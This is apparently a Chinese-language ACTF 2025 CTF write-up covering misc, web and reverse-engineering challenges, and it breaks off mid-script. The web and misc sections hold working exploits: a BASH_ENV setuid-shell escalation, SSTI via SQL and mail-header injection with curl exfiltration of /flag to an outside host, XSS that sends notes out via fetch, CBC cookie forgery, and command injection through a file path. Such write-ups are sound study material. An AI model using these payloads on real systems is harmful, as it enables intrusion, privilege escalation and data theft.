00000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000100000000000000000000000100000000000100000000000000000000000000000000000000000000000000000000000000111011100001010100000000000000010000000000100000000000000000000100000000000000000000100000000000000000000100000000000000000000000000000000000000010000000000000000000000100000000000000000000000000000000000000000100000000000000000000100000000000000000000000000000000000000000100000000000000000000000000000000000000000100000000000000000000000000000000000000000000100000000000000000000000000000000000000000000001000000000000000000000000000000000
```

flag：ACTF{QQQRCode_is_iiint3r3st1ng}

### Master of Movie

Easy_0

yandex搜到电影名为大都会 Metropolis，得到IMDb号tt0017136

Easy_1

在 https://saucenao.com/ 网站上搜到该图片的来源

Nekojiru Gekijou Jirujiru Original - 16-18 TV Series (1999) - 27 Episodes

JP Title: ねこぢる劇場 ぢるぢるORIGINAL EP Name: Festival Chapter Est Time: 00:02:36 / 00:04:08

得到IMDb号tt8893624

Easy_2

百度识图得到电影名股疯，得知IMDb号为tt0109946

Easy_3

谷歌识图得到电影名为The substance，IMDb号为tt17526714

Easy_4

被看番的师傅发现了，得到番名碰之道，得到IMDb号tt31309480

Easy_5

谷歌搜图得到电影名头号战队豪兽者，进而得到IMDb号tt34382036

Easy_6

谷歌识图搜到高相似度图片

点击来源得知电影名为Hamilton，得到IMDb号tt8503618

Easy_7

在yandex搜到电影名为the room

Easy_8

在yandex搜到电影名为Baraka，得到IMDb号为tt0103767

Easy_9

在yandex搜到电影名为pulp fiction，得到IMDb号为tt0110912

Hard_1

百度识图搜到电影名东邪西毒，得到IMDb号tt0109688

Hard_3

谷歌识图得到相似电影场景，得知是印度电影流浪者，查得英文名awaara，得到IMDb号tt0043306

Hard_4

必应识图看到高相似度动画角色

得到电影名 The Forgotten Children .（ los niños olvidados ），IMDb号tt5004766

最后对IMDd号进行汇总，并使用验证码脚本爆破，得到flag，IMDb汇总：

easy0:tt0017136 Metropolis

easy1:tt8893624 Nekojiru gekijô - jirujiru Original

easy2:tt0109946 股疯

easy3:tt17526714 the substance

easy4:tt31309480 碰之道 (ぽんのみち) Ep.04

easy5：tt34382036 头号战队豪兽者

easy6：tt8503618 HAMILTON Disney (2020)

easy7：tt0368226 the room

easy8: tt0103767 Baraka

easy9：tt0110912 pulp fiction

hard0：

hard1：tt0109688 东邪西毒

hard2：

hard3：tt0043306 流浪者

hard4：tt5004766 Psiconautas, los niños olvidados

验证码爆破脚本：

```python
import
 hashlib

import
 itertools

# 固定后5位

suffix 
=
 
'gg1zp'

charset 
=
 
'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'

def
 
find_string
(
)
:

 
for
 prefix 
in
 itertools
.
product
(
charset
,
 repeat
=
4
)
:

 candidate 
=
 
''
.
join
(
prefix
)
 
+
 suffix
 sha256_hash 
=
 hashlib
.
sha256
(
candidate
.
encode
(
)
)
.
hexdigest
(
)

 
if
 sha256_hash
.
startswith
(
'6b5861'
)
:

 
print
(
f"Found: 
{
candidate
[
:
4]
}
"
)

 
return
 candidate
,
 sha256_hash
 
print
(
"Not found."
)

if
 __name__ 
==
 
'__main__'
:

 find_string
(
)
```

Flag: ACTF{IMDBMASTER_uw@tcHed@L0toFmoV1e|tt0118694}

### Hard guess

附件给了一个html文件，里面有关于SSH用户名和密码的一些提示

经过猜测和尝试，得到SSH的用户名为：KatoMegumi，SSH的密码为：Megumi960923

程序通过 bash -c 执行命令（ system("bash -c \"echo 'Who are you?'\""") ）可利用 BASH_ENV 环境变量加载恶意配置

```bash
echo
 
'cp /bin/bash /tmp/root_shell; chmod +xs /tmp/root_shell'
 
>
 /tmp/exploit

export
 
BASH_ENV
=
/tmp/exploit
./hello 
# 输入 'n' 触发 bash -c

/tmp/root_shell 
-p
 
# 获取 root shell
```

成功拿到root，直接读取root目录下的flag即可

### signin

题目给了一个Github仓库的链接：

签到： https://github.com/team-s2/ACTF-2025

我们直接访问，然后在项目的Commit历史记录中即可找到flag： ACTF{w3lc0ME2aCtf2O25h@veAn1ceDAY}

## WEB

### Excellent-Site

/admin 中存在SSTI模板注入，注入点 page_content 是从本地 http://ezmail.org 中获取的，可以利用 /news 中的SQL注入返回 SSTI payload ；

```bash
http://ezmail.org:3000/news?id
=
-1 UNION SELECT 
'{{lipsum.__globals__.os.popen("sleep 5").read()}}'
```

只有本地IP才能访问 /admin ，需要利用 /bot，bot 获取邮件主题作为请求url、响应内容为page_content值，因此只需 /report 发送主题为上面 SSTI payload的邮件，bot访问就可以实现SSTI；

/report 中发送邮件的发件人是 ignored@ezmail.org ，而 get_subjects 方法中只接收来自 admin@ezmail.org 的邮件，所以还要通过邮件头注入修改发件人为 admin@ezmail.org ；

最终exp如下，curl外带flag；

```python
import
 time

import
 requests

url 
=
 
"http://223.112.5.141:60524/"

# SSTI Payload

payload 
=
 
"{{lipsum.__globals__.os.popen(\"curl%20http://x.x.x.x:7788/`cat /flag|base64`\").read()}}"

# 邮件头注入

subject 
=
 
f"http://ezmail.org:3000/news?id=-1 UNION SELECT '
{
payload
}
'\r\nFrom: admin@ezmail.org\r\nResent-From: admin@ezmail.org"

start 
=
 time
.
time
(
)

data 
=
 
{
"url"
:
 subject
,
 
"content"
:
 
"haha"
}

res_1 
=
 requests
.
post
(
f"
{
url
}
/report"
,
 data
=
data
)

res_2 
=
 requests
.
get
(
f"
{
url
}
/bot"
)

print
(
time
.
time
(
)
 
-
 start
)
```

### eznote

在 app.js 中，/note 用于创建笔记，通过 /note/:noteId 方式可访问笔记，/report 可让 bot 去访问指定 url ；

而在 bot.js 的 visit 函数中，bot 会将 flag 作为 title 创建 note、再访问 /report 指定的 url；

因此，只需获得 bot 创建 note 的 id ，就可以访问 /note/:noteId 获得flag，利用javascript伪协议，在 /report 中提交如下 url 参数，通过 xss 获得 bot 的 noteId ，进而获得 flag；

```javascript
javascript
:
fetch
(
'/notes'
)
.
then
(
r
=>
r
.
text
(
)
)
.
then
(
d
=>
{
new
 
Image
(
)
.
src
=
'http://x.x.x.x:7788/?data='
+
encodeURIComponent
(
d
)
}
)
```

### Not so web1

考察CBC字节反转攻击，先在/register注册一个 username='bdmin'，password='123'

拿到cookie，也就是(CBC的密文)。

本地测试发现这个时候密文对应的明文是形如这样的， b'{"name": "bdmin", "password_raw": "123", "register_time": 1745636950}\r\r\r\r\r\r\r\r\r\r\r\r\r' ，register_time会不一样。

这个时候更改IV，使得解密结果为 b'{"name": "admin", "password_raw": "123", "register_time": 1745636950}\r\r\r\r\r\r\r\r\r\r\r\r\r' 即可

```python
import
 base64

from
 Crypto
.
Util
.
number 
import
 
*

import
 requests

url 
=
 
"http://61.147.171.105:50017"

data 
=
 
{
"username"
:
 
"bdmin"
,
 
"password"
:
 
"123"
}

session 
=
 requests
.
session
(
)

r 
=
 session
.
post
(
url 
+
 
"/login"
,
 data
=
data
)

token 
=
 base64
.
b64decode
(
session
.
cookies
.
get_dict
(
)
[
'jwbcookie'
]
.
strip
(
)
)

iv 
=
 token
[
:
16
]

cipher 
=
 token
[
16
:
]

plaintext 
=
 
b'{"name": "bdmin", "password_raw": "123", "register_time": 1745636950}\r\r\r\r\r\r\r\r\r\r\r\r\r'

# target = b'{"name": "admin", "password_raw": "123", "register_time": 1745636950}\r\r\r\r\r\r\r\r\r\r\r\r\r'

tmp 
=
 iv
[
10
]
 
^
 
ord
(
'b'
)
 
^
 
ord
(
'a'
)

newIV 
=
 iv
[
:
10
]
 
+
 long_to_bytes
(
tmp
)
 
+
 iv
[
11
:
]

newtoken 
=
 newIV 
+
 cipher
header 
=
 
{
"Cookie"
:
 
b"jwbcookie="
 
+
 base64
.
b64encode
(
newtoken
)
}

r 
=
 session
.
get
(
url 
+
 
"/home"
,
 headers
=
header
,
 allow_redirects
=
False
)

if
 r
.
status_code 
!=
 
302
:

 
print
(
r
.
status_code
)

 
print
(
f"cookie: 
{
base64
.
b64encode
(
newtoken
)
}
"
)
```

伪造cookie得到admin权限。

然后SSTI拿flag就行

ACTF{n3vEr_imPlem3nT_SuCh_Iv_HIJacK4bl3_C00Kie}

### Not so web2

这题把签名换成了PKCS#1_v1.5，注意到关键函数:

```python
def
 
parse_cookie
(
cookie_b64
:
 
str
)
 
-
>
 Tuple
[
bool
,
 
str
]
:

 
if
 
not
 cookie_b64
:

 
return
 
False
,
 
""

 
try
:

 cookie 
=
 base64
.
b64decode
(
cookie_b64
,
 validate
=
True
)
.
decode
(
)

 
except
 binascii
.
Error
:

 
return
 
False
,
 
""

 
try
:

 msg_str
,
 sig_hex 
=
 cookie
.
split
(
"&"
)

 
except
 Exception
:

 
return
 
False
,
 
""

 msg_dict 
=
 json
.
loads
(
msg_str
)

 msg_str_bytes 
=
 msg_str
.
encode
(
)

 msg_hash 
=
 SHA256
.
new
(
msg_str_bytes
)

 sig 
=
 
bytes
.
fromhex
(
sig_hex
)

 
try
:

 PKCS1_v1_5
.
new
(
public_key
)
.
verify
(
msg_hash
,
 sig
)

 valid 
=
 
True

 
except
 
(
ValueError
,
 TypeError
)
:

 valid 
=
 
False

 
return
 valid
,
 msg_dict
.
get
(
"user_name"
)
```

这里只要让 PKCS1_v1_5.new(public_key).verify(msg_hash, sig) 不抛出错误就能让valid为True，并不需要让 PKCS1_v1_5.new(public_key).verify(msg_hash, sig) 返回True。随便注册一个号，把user_name改成admin就行

用fenjing生成一个payload

```python
from
 fenjing 
import
 exec_cmd_payload
,
 config_payload

import
 logging

import
 urllib
logging
.
basicConfig
(
level
=
logging
.
INFO
)

def
 
waf
(
s
:
 
str
)
:
 
# 如果字符串s可以通过waf则返回True, 否则返回False

 blacklist 
=
 
[
"'"
,
 
"_"
,
 
"#"
,
 
"&"
,
 
";"
]

 
return
 
all
(
word 
not
 
in
 s 
for
 word 
in
 blacklist
)

if
 __name__ 
==
 
"__main__"
:

 shell_payload
,
 _ 
=
 exec_cmd_payload
(
waf
,
 
"grep -r 'ACTF{'"
)

 shell_payload 
=
 urllib
.
parse
.
quote
(
shell_payload
)

 
print
(
f"
{
shell_payload
=
}
"
)
```

得到

```bash
%7B%25set%20gr%3D%22%5Cx67%5Cx72%5Cx65%5Cx70%5Cx20%5Cx2d%5Cx72%5Cx20%5Cx27%5Cx41%5Cx43%5Cx54%5Cx46%5Cx7b%5Cx27%22%25%7D%7B%25set%20qw%3Dlipsum%7Cescape%7Cbatch%2822%29%7Cfirst%7Clast%25%7D%7B%25set%20gl%3Dqw%2A2%2B%22globals%22%2Bqw%2A2%25%7D%7B%25set%20bu%3Dqw%2A2%2B%22builtins%22%2Bqw%2A2%25%7D%7B%25set%20im%3Dqw%2A2%2B%22import%22%2Bqw%2A2%25%7D%7B%7Bg.pop%5Bgl%5D%5Bbu%5D%5Bim%5D%28%22os%22%29.popen%28gr%29.read%28%29%7D%7D
```

ACTF{CvE-2014-0160-Yyds_h34R78LeEd_ooB_D47A_onLY}

### ACTF upload

注册账号后获得随便上传一个文件，测试接口有任意文件读取

路径穿越读取源码 app.py

```python
import
 uuid

import
 os

import
 hashlib

import
 base64

from
 flask 
import
 Flask
,
 request
,
 redirect
,
 url_for
,
 flash
,
 session

app 
=
 Flask
(
__name__
)

app
.
secret_key 
=
 os
.
getenv
(
'SECRET_KEY'
)

@app
.
route
(
'/'
)

def
 
index
(
)
:

 
if
 session
.
get
(
'username'
)
:

 
return
 redirect
(
url_for
(
'upload'
)
)

 
else
:

 
return
 redirect
(
url_for
(
'login'
)
)

@app
.
route
(
'/login'
,
 methods
=
[
'POST'
,
 
'GET'
]
)

def
 
login
(
)
:

 
if
 request
.
method 
==
 
'POST'
:

 username 
=
 request
.
form
[
'username'
]

 password 
=
 request
.
form
[
'password'
]

 
if
 username 
==
 
'admin'
:

 
if
 hashlib
.
sha256
(
password
.
encode
(
)
)
.
hexdigest
(
)
 
==
 
'32783cef30bc23d9549623aa48aa8556346d78bd3ca604f277d63d6e573e8ce0'
:

 session
[
'username'
]
 
=
 username
 
return
 redirect
(
url_for
(
'index'
)
)

 
else
:

 flash
(
'Invalid password'
)

 
else
:

 session
[
'username'
]
 
=
 username
 
return
 redirect
(
url_for
(
'index'
)
)

 
else
:

 
return
 
'''
 <h1>Login</h1>
 <h2>No need to register.</h2>
 <form action="/login" method="post">
 <label for="username">Username:</label>
 <input type="text" id="username" name="username" required>
 <br>
 <label for="password">Password:</label>
 <input type="password" id="password" name="password" required>
 <br>
 <input type="submit" value="Login">
 </form>
 '''

@app
.
route
(
'/upload'
,
 methods
=
[
'POST'
,
 
'GET'
]
)

def
 
upload
(
)
:

 
if
 
not
 session
.
get
(
'username'
)
:

 
return
 redirect
(
url_for
(
'login'
)
)

 
 
if
 request
.
method 
==
 
'POST'
:

 f 
=
 request
.
files
[
'file'
]

 file_path 
=
 
str
(
uuid
.
uuid4
(
)
)
 
+
 
'_'
 
+
 f
.
filename
 f
.
save
(
'./uploads/'
 
+
 file_path
)

 
return
 redirect
(
f'/upload?file_path=
{
file_path
}
'
)

 
 
else
:

 
if
 
not
 request
.
args
.
get
(
'file_path'
)
:

 
return
 
'''
 <h1>Upload Image</h1>
 
 <form action="/upload" method="post" enctype="multipart/form-data">
 <input type="file" name="file">
 <input type="submit" value="Upload">
 </form>
 '''

 
 
else
:

 file_path 
=
 
'./uploads/'
 
+
 request
.
args
.
get
(
'file_path'
)

 
if
 session
.
get
(
'username'
)
 
!=
 
'admin'
:

 
with
 
open
(
file_path
,
 
'rb'
)
 
as
 f
:

 content 
=
 f
.
read
(
)

 b64 
=
 base64
.
b64encode
(
content
)

 
return
 
f'<img src="data:image/png;base64,
{
b64
.
decode
(
)
}
" alt="Uploaded Image">'

 
else
:

 os
.
system
(
f'base64 
{
file_path
}
 > /tmp/
{
file_path
}
.b64'
)

 
# with open(f'/tmp/{file_path}.b64', 'r') as f:

 
# return f'<img src="data:image/png;base64,{f.read()}" alt="Uploaded Image">'

 
return
 
'Sorry, but you are not allowed to view this image.'

 

if
 __name__ 
==
 
'__main__'
:

 app
.
run
(
host
=
'0.0.0.0'
,
 port
=
5000
)
```

在 /upload 路由，当用户以 admin 身份登录并通过 GET 请求访问，且提供了 file_path 参数时

执行 os.system(f'base64 {file_path} > /tmp/{file_path}.b64')

可以构造一个包含 shell 命令的 file_path 参数发送 GET 请求到 /upload

例如： file_path=filename.txt; ls /;

填充的语句为 base64 filename.txt; ls /; > /tmp/filename.txt; ls /;.b64

查一下 admin 的哈希，明文是 backdoor

构造的命令执行后并不会传递执行结果，所以需要写入一个文件作为载体来读取RCE结果

于是构造 1.txt; ls / > result.txt;

生成的 result.txt 与 app.py 在同一个路径当中

这里需要使用admin权限执行，然后再使用非admin用户来读取文件内容

```bash
/upload?file_path
=
..
/
..
/
..
/
..
/etc/passwd
;
%20ls%20/%20%3E%20ex.txt
;

/upload?file_path
=
..
/ex.txt
```

直接利用file_path读取即可

```bash
/upload?file_path
=
..
/
..
/
..
/
..
/Fl4g_is_H3r3
```

## RE

### ezFPGA

Verilog的程序,使用deepseek翻译成Python代码，大致如下，先对flag做运算后再进行魔改RC4，异或变成了加法运算

```python
class
 
Encryptor
:

 
def
 
__init__
(
self
,
 flag
=
None
)
:

 
# 初始化参数

 self
.
FLAG 
=
 
list
(
b"ACTF{testflag}"
)
 
if
 flag 
is
 
None
 
else
 
list
(
flag
)

 self
.
l 
=
 
len
(
self
.
FLAG
)

 
# 初始化数组

 self
.
aa 
=
 
[
0
]
 
*
 
39
 
# 39字节数组

 
# 填充 FLAG 到 aa 的前 l 个位置

 
for
 i 
in
 
range
(
self
.
l
)
:

 self
.
aa
[
i
]
 
=
 self
.
FLAG
[
i
]

 
# 后续位置补零（Verilog generate 行为）

 
# 固定系数数组

 self
.
ab 
=
 
[
11
,
 
4
,
 
5
,
 
14
]

 
# 计算 ac 数组

 self
.
ac 
=
 
[
]

 
for
 i 
in
 
range
(
36
)
:

 val 
=
 
(
self
.
aa
[
i
]
 
*
 self
.
ab
[
0
]
 
+

 self
.
aa
[
i 
+
 
1
]
 
*
 self
.
ab
[
1
]
 
+

 self
.
aa
[
i 
+
 
2
]
 
*
 self
.
ab
[
2
]
 
+

 self
.
aa
[
i 
+
 
3
]
 
*
 self
.
ab
[
3
]
)
 
%
 
256

 self
.
ac
.
append
(
val
)

 
# 固定矩阵 ad

 self
.
ad 
=
 
[

 
116
,
 
174
,
 
193
,
 
124
,
 
102
,
 
100
,
 
11
,
 
193
,
 
115
,
 
4
,
 
127
,
 
139
,
 
98
,
 
214
,
 
197
,
 
145
,

 
97
,
 
151
,
 
31
,
 
30
,
 
117
,
 
15
,
 
230
,
 
179
,
 
235
,
 
25
,
 
244
,
 
202
,
 
73
,
 
222
,
 
15
,
 
191
,
 
119
,
 
140
,
 
94
,
 
32

 
]

 
# 计算 ae 数组

 self
.
ae 
=
 
[
]

 
for
 i 
in
 
range
(
36
)
:

 base 
=
 
(
i 
//
 
6
)
 
*
 
6

 col 
=
 i 
%
 
6

 ae_val 
=
 
(

 self
.
ac
[
base
]
 
*
 self
.
ad
[
col
]
 
+

 self
.
ac
[
base 
+
 
1
]
 
*
 self
.
ad
[
col 
+
 
6
]
 
+

 self
.
ac
[
base 
+
 
2
]
 
*
 self
.
ad
[
col 
+
 
12
]
 
+

 self
.
ac
[
base 
+
 
3
]
 
*
 self
.
ad
[
col 
+
 
18
]
 
+

 self
.
ac
[
base 
+
 
4
]
 
*
 self
.
ad
[
col 
+
 
24
]
 
+

 self
.
ac
[
base 
+
 
5
]
 
*
 self
.
ad
[
col 
+
 
30
]

 
)
 
%
 
256

 self
.
ae
.
append
(
ae_val
)

 
# RC4 相关变量

 self
.
ba 
=
 
list
(
range
(
256
)
)
 
# 初始化 S-box

 self
.
db 
=
 
list
(
b"eclipsky"
)
 
# 密钥

 self
.
af 
=
 
[
0
]
 
*
 
36

 
# 状态机寄存器

 self
.
ca 
=
 
0

 self
.
cb 
=
 
0

 self
.
cg 
=
 
0

 self
.
da 
=
 
0

 self
.
cypher 
=
 
0

 self
.
state 
=
 
"S1"
 
# 初始状态（复位后进入 S1）

 
# 临时变量

 self
.
cd 
=
 
0

 self
.
ce 
=
 
0

 self
.
cf 
=
 
0

 self
.
ch 
=
 
0

 
def
 
_update_temp_vars
(
self
)
:

 
"""更新组合逻辑变量"""

 self
.
cd 
=
 
(
self
.
ca 
+
 
1
)
 
%
 
256

 self
.
ce 
=
 
(
self
.
cb 
+
 self
.
ba
[
self
.
cd
]
)
 
%
 
256

 self
.
cf 
=
 
(
self
.
ba
[
self
.
cd
]
 
+
 self
.
ba
[
self
.
ce
]
)
 
%
 
256

 self
.
ch 
=
 
(
self
.
cg 
+
 self
.
ba
[
self
.
da
]
 
+
 self
.
db
[
self
.
da 
%
 
8
]
)
 
%
 
256

 
def
 
clock
(
self
,
 rst
=
False
)
:

 
"""模拟时钟上升沿触发"""

 
if
 rst
:

 
# 复位逻辑

 self
.
ca 
=
 
0

 self
.
cb 
=
 
0

 self
.
cg 
=
 
0

 self
.
da 
=
 
0

 self
.
cypher 
=
 
0

 self
.
state 
=
 
"S1"

 self
.
ba 
=
 
list
(
range
(
256
)
)
 
# 重置 S-box

 
return

 
# 组合逻辑更新

 self
.
_update_temp_vars
(
)

 
# 状态机逻辑

 
if
 self
.
state 
==
 
"S0"
:

 
if
 self
.
da 
!=
 
255
:

 self
.
ba
[
self
.
da
]
 
=
 self
.
da
 self
.
da 
+=
 
1

 
else
:

 self
.
ba
[
self
.
da
]
 
=
 self
.
da
 self
.
da 
=
 
0

 self
.
state 
=
 
"S1"

 
elif
 self
.
state 
==
 
"S1"
:

 
if
 self
.
da 
!=
 
255
:

 
# 交换 ba[da] 和 ba[ch]

 self
.
ba
[
self
.
da
]
,
 self
.
ba
[
self
.
ch
]
 
=
 self
.
ba
[
self
.
ch
]
,
 self
.
ba
[
self
.
da
]

 self
.
cg 
=
 self
.
ch
 self
.
da 
+=
 
1

 
else
:

 self
.
ba
[
self
.
da
]
,
 self
.
ba
[
self
.
ch
]
 
=
 self
.
ba
[
self
.
ch
]
,
 self
.
ba
[
self
.
da
]

 self
.
da 
=
 
0

 self
.
state 
=
 
"S2"

 
elif
 self
.
state 
==
 
"S2"
:

 
if
 self
.
da 
<
 
36
:

 
# 交换 ba[cd] 和 ba[ce]

 self
.
ba
[
self
.
cd
]
,
 self
.
ba
[
self
.
ce
]
 
=
 self
.
ba
[
self
.
ce
]
,
 self
.
ba
[
self
.
cd
]

 
# 生成 af

 self
.
af
[
self
.
da
]
 
=
 
(
self
.
ba
[
self
.
cf
]
 
+
 self
.
ae
[
self
.
da
]
)
 
&
 
0xff

 self
.
ca 
=
 self
.
cd
 self
.
cb 
=
 self
.
ce
 self
.
da 
+=
 
1

 
else
:

 self
.
da 
=
 
0

 self
.
state 
=
 
"S3"

 
elif
 self
.
state 
==
 
"S3"
:

 
if
 self
.
da 
<
 
36
:

 self
.
cypher 
=
 self
.
af
[
self
.
da
]

 self
.
da 
+=
 
1

 
else
:

 self
.
cypher 
=
 
0

 
def
 
run_simulation
(
self
,
 cycles
=
1000
)
:

 
"""运行完整加密流程"""

 
# 复位初始化

 self
.
clock
(
rst
=
True
)

 
# 运行状态机

 
for
 _ 
in
 
range
(
cycles
)
:

 self
.
clock
(
)

 
if
 self
.
state 
==
 
"S3"
 
and
 self
.
da 
>=
 
36
:

 
break

 
def
 
get_cypher
(
self
)
:

 
"""获取加密结果"""

 
return
 
bytes
(
self
.
af
)

# 使用示例

if
 __name__ 
==
 
"__main__"
:

 
# 实例化加密模块

 enc 
=
 Encryptor
(
)

 
# 运行仿真

 enc
.
run_simulation
(
)

 
# 输出密文

 
print
(
"Generated Cypher:"
,
 enc
.
get_cypher
(
)
.
hex
(
)
)
```

分析testbench.v文件会将所有信号都纯在Testbench.vcd文件中,密文也在其中

使用GTKWave提取密文

一开始提取的密文是这样的但是反复测试发现解密不出,使用自定义加密后的数据测试发现可以解密出,考虑是密文的问题,最后的00应该不属于密文范围内,但是这样一来只有35个密文

尝试在所有下标处插入0 - 255范围内的字符进行解密,在下标7的位置插入0x25得出flag

```python
from
 z3 
import
 
*

def
 
process_data
(
param_a
,
 param_b
)
:

 arr 
=
 
list
(
range
(
256
)
)

 idx 
=
 
0

 
for
 i 
in
 
range
(
256
)
:

 idx 
=
 
(
idx 
+
 arr
[
i
]
 
+
 
(
param_a
[
i 
%
 
len
(
param_a
)
]
)
)
 
%
 
256

 arr
[
i
]
,
 arr
[
idx
]
 
=
 arr
[
idx
]
,
 arr
[
i
]

 x 
=
 y 
=
 
0

 output 
=
 
[
]

 
for
 b 
in
 param_b
:

 x 
=
 
(
x 
+
 
1
)
 
%
 
256

 y 
=
 
(
y 
+
 arr
[
x
]
)
 
%
 
256

 arr
[
x
]
,
 arr
[
y
]
 
=
 arr
[
y
]
,
 arr
[
x
]

 v2 
=
 arr
[
(
arr
[
x
]
 
+
 arr
[
y
]
)
 
%
 
256
]

 output
.
append
(
(
b 
-
 v2
)
 
&
 
0xff
)

 
return
 output

original_data_list 
=
 
[

 
0xAD
,
 
0x00
,
 
0xC0
,
 
0x9F
,
 
0x16
,
 
0x17
,
 
0xEC
,
 
0x25
,

 
0x1F
,
 
0x12
,
 
0xE2
,
 
0x7F
,
 
0x9F
,
 
0x37
,
 
0x53
,
 
0x12
,

 
0xBA
,
 
0x8D
,
 
0x38
,
 
0x60
,
 
0x14
,
 
0x1B
,
 
0x31
,
 
0x8E
,

 
0x13
,
 
0xE2
,
 
0x56
,
 
0x0A
,
 
0x1A
,
 
0x25
,
 
0xB9
,
 
0x80
,

 
0x73
,
 
0x8A
,
 
0x60

]

secret_code 
=
 
b"eclipsky"

ad 
=
 
[
116
,
 
174
,
 
193
,
 
124
,
 
102
,
 
100
,
 
11
,
 
193
,
 
115
,
 
4
,
 
127
,
 
139
,
 
98
,
 
214
,
 
197
,
 
145
,
 
97
,
 
151
,
 
31
,
 
30
,
 
117
,
 
15
,
 
230
,
 
179
,
 
235
,
 
25
,
 
244
,
 
202
,
 
73
,
 
222
,
 
15
,
 
191
,
 
119
,
 
140
,
 
94
,
 
32
]

ab 
=
 
[
11
,
 
4
,
 
5
,
 
14
]

for
 pos 
in
 
range
(
len
(
original_data_list
)
 
+
 
1
)
:

 
for
 byte 
in
 
range
(
256
)
:

 new_data_list 
=
 original_data_list
.
copy
(
)

 new_data_list
.
insert
(
pos
,
 byte
)

 input_data 
=
 
bytes
(
new_data_list
)

 enc 
=
 process_data
(
secret_code
,
 input_data
)

 
if
 
len
(
enc
)
 
!=
 
36
:

 
continue

 s 
=
 Solver
(
)

 flag 
=
 
[
BitVec
(
f"v
{
i
}
"
,
 
8
)
 
for
 i 
in
 
range
(
36
)
]

 aa 
=
 
[
0
]
 
*
 
39

 
for
 i 
in
 
range
(
len
(
flag
)
)
:

 aa
[
i
]
 
=
 flag
[
i
]

 ac 
=
 
[
]

 
for
 i 
in
 
range
(
36
)
:

 ac
.
append
(
(
aa
[
i
]
 
*
 ab
[
0
]
 
+
 aa
[
i 
+
 
1
]
 
*
 ab
[
1
]
 
+
 aa
[
i 
+
 
2
]
 
*
 ab
[
2
]
 
+
 aa
[
i 
+
 
3
]
 
*
 ab
[
3
]
)
 
&
 
0xFF
)

 ae 
=
 
[
]

 
for
 i 
in
 
range
(
36
)
:

 base 
=
 
(
i 
//
 
6
)
 
*
 
6

 col 
=
 i 
%
 
6

 ae_i 
=
 
(

 ac
[
base
]
 
*
 ad
[
col
]
 
+

 ac
[
base 
+
 
1
]
 
*
 ad
[
col 
+
 
6
]
 
+

 ac
[
base 
+
 
2
]
 
*
 ad
[
col 
+
 
12
]
 
+

 ac
[
base 
+
 
3
]
 
*
 ad
[
col 
+
 
18
]
 
+

 ac
[
base 
+
 
4
]
 
*
 ad
[
col 
+
 
24
]
 
+

 ac
[
base 
+
 
5
]
 
*
 ad
[
col 
+
 
30
]

 
)
 
&
 
0xFF

 ae
.
append
(
ae_i
)

 s
.
add
(
flag
[
0
]
 
==
 
ord
(
'A'
)
)

 s
.
add
(
flag
[
1
]
 
==
 
ord
(
'C'
)
)

 s
.
add
(
flag
[
2
]
 
==
 
ord
(
'T'
)
)

 s
.
add
(
flag
[
3
]
 
==
 
ord
(
'F'
)
)

 s
.
add
(
flag
[
4
]
 
==
 
ord
(
'{'
)
)

 
for
 i 
in
 
range
(
36
)
:

 s
.
add
(
ae
[
i
]
 
==
 enc
[
i
]
)

 
if
 s
.
check
(
)
 
==
 sat
:

 
print
(
f"Found possible byte: 0x
{
byte
:
02x
}
 at position 
{
pos
}
"
)

 model 
=
 s
.
model
(
)

 flag_str 
=
 
''
.
join
(
[
chr
(
model
[
flag
[
i
]
]
.
as_long
(
)
)
 
for
 i 
in
 
range
(
36
)
]
)

 
print
(
f"Flag: 
{
flag_str
}
"
)

 exit
(
0
)

print
(
"No valid byte found."
)
```

### deeptx

ida打开，逻辑比较简单，读取判断14+50+1024字节的文件头，通过Layer1,Layer2,Layer3三个函数进行加密：

使用cuda toolkit进行dump：

```bash
cuobjdump --dump-ptx quiz 
>
 cubin_dump.txt
```

对函数功能进行分析：

Layer1是对图像进行卷积，Layer2是对像素位置进行查表替换，Layer3是对像素值进行异或、XTEA加密、异或、查表累加替换

对每个部分进行分别解密：

查表替换逆向：

```cpp
#
include
 
<stdio.h>

#
include
 
<stdlib.h>

#
include
 
<string.h>

#
include
 
<windows.h>

#
include
 
<ctype.h>

#
include
 
<stdint.h>

#
include
 
<omp.h>

#
include
"box.h"

int
 total_threads
=
256
;

uint8_t
 rsbox
[
256
]
=
{
}
;

void
 
r6
(
uint8_t
 
*
input
,
 
uint8_t
*
 output
,
 
uint32_t
 tid
,
 
uint32_t
 bid
)
{

 
uint32_t
 global_idx 
=
 bid 
*
 total_threads 
+
 tid
;

 
uint8_t
 accum 
=
 input
[
global_idx
]
;

 
for
 
(
uint32_t
 i 
=
 
4137823
-
1
;
 i 
>=
8
;
 i
--
)
 
{

 
uint8_t
 mixed
=
rsbox
[
accum
]
;

 
uint8_t
 tbox_val 
=
 cuda_tbox
[
i 
&
 
0xFF
]
;

 mixed 
^=
 tbox_val
;

 accum 
=
 
(
mixed 
-
 
(
uint8_t
)
(
bid 
^
 tid
)
)
*
197
;

 accum 
=
 
(
(
accum 
>>
 
3
)
 
|
 
(
accum 
<<
 
5
)
)
 
&
 
0xFF
;

 
}

 output
[
global_idx
]
 
=
 accum
;

}

int
 
main
(
)
 
{

 FILE
*
 fp
=
fopen
(
"E:\\Desktop\\reverse\\deep_flag.bmp"
,
"rb"
)
;

 
uint8_t
 head
[
55
]
=
{
}
,
td
[
1024
]
=
{
}
,
data
[
0x10000
]
=
{
}
;

 
uint8_t
 in
[
0x10000
]
=
{
}
,
out
[
0x10000
]
=
{
}
;

 
fread
(
head
,
1
,
54
,
fp
)
;

 
fread
(
td
,
1
,
1024
,
fp
)
;

 
fread
(
data
,
1
,
0x10000
,
fp
)
;

 
fclose
(
fp
)
;

 
for
(
int
 i
=
0
;
i
<
256
;
i
++
)
{

 rsbox
[
cuda_sbox
[
i
]
]
=
i
;

 
}

 
 
printf
(
"processing r6\n"
)
;

 
#
pragma
 
omp parallel 
for

 
for
(
int
 i
=
255
;
i
>=
0
;
i
--
)
{

 
for
(
int
 j
=
255
;
j
>=
0
;
j
--
)
{

 
r6
(
data
,
out
,
j
,
i
)
;

 
}

 
}

 fp
=
fopen
(
"E:\\Desktop\\reverse\\middle_flag.bmp"
,
"wb"
)
;

 
fwrite
(
head
,
1
,
54
,
fp
)
;

 
fwrite
(
td
,
1
,
1024
,
fp
)
;

 
fwrite
(
out
,
1
,
0x10000
,
fp
)
;

 
fclose
(
fp
)
;

}
```

线性方程求解：

```python
import
 numpy 
as
 np

from
 tqdm 
import
 tqdm

cuda_sbox 
